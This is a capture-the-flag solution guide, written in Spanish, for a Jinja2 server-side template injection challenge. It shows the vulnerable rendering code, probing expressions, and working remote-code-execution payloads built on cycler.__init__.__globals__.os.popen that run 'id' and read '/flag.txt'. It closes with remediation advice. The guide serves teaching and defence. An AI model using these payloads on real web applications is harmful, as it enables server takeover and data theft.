# Guia de Solucion: Web Server-Side Template Injection (SSTI)

> **Reto:** CyberReport Studio  
> **Categoria:** Web  
> **Dificultad:** Media (250 puntos)  
> **Vulnerabilidad:** CWE-1336 (Inyeccion de Plantillas en Servidor - Jinja2) / CWE-94 (Inyeccion de Codigo)  
> **Objetivo:** Ejecutar comandos en el contenedor y leer `/flag.txt`  

---

## 1. Analisis de la Vulnerabilidad

La aplicacion compila directamente cadenas provistas por el usuario en el motor Jinja2:

```python
env = jinja2.Environment(autoescape=False)
tpl = env.from_string(template_raw)
rendered_output = tpl.render(analyst=analyst_name, title=report_title)
```

Al compilar entradas no confiables sin sandboxing, el motor evalua expresiones delimitadas por `{{ ... }}` y bloques `{% ... %}`, permitiendo invocar metodos internos de Python.

---

## 2. Pasos de Explotacion

### Paso 1: Reconocimiento
Enviar la expresion matematica:
```jinja2
{{ 7 * 7 }}
```
El motor devuelve `49`, confirmando la evaluacion dinamica.

### Paso 2: Identificacion del Entorno
Consultar la clase del contexto actual:
```jinja2
{{ self.__class__.__name__ }}
```
Devuelve `TemplateReference`, indicando un entorno Jinja2 estandar.

### Paso 3: Escalada a Ejecucion Remota de Codigo (RCE)
Para acceder a funciones de ejecucion del sistema operativo:

```jinja2
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```
Devuelve: `uid=1000(ctfplayer) gid=1000(ctfplayer) groups=1000(ctfplayer)`.

### Paso 4: Captura de la Flag
Leer el archivo `/flag.txt`:
```jinja2
{{ cycler.__init__.__globals__.os.popen('cat /flag.txt').read() }}
```

El servidor responde con la bandera en formato estandar `CTF{...}` para su envio en la plataforma.

---

## 3. Remediacion

1. Separar codigo de datos utilizando plantillas estaticas prediseñadas.
2. Si se requiere personalizacion por parte del usuario, implementar `jinja2.sandbox.SandboxedEnvironment`.
3. Mantener el principio de minimo privilegio ejecutando el servicio con usuario sin privilegios.
